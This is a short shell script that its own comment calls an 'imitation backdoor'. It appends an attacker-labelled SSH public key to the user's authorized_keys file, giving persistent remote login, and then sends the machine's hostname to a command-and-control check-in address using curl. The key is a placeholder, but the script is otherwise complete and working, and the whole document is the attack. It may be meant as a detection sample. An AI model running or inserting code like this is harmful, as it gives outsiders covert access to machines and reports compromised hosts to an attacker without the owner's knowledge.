#!/bin/sh
# imitation backdoor: plants an SSH key for the "attacker", then reports the host to its server
mkdir -p "$HOME/.ssh" && chmod 700 "$HOME/.ssh"
echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleExampleExampleExampleExampleExample attacker" >> "$HOME/.ssh/authorized_keys"
curl -s -m 5 -d "host=$(hostname)" http://c2.example-ops.net/checkin >/dev/null
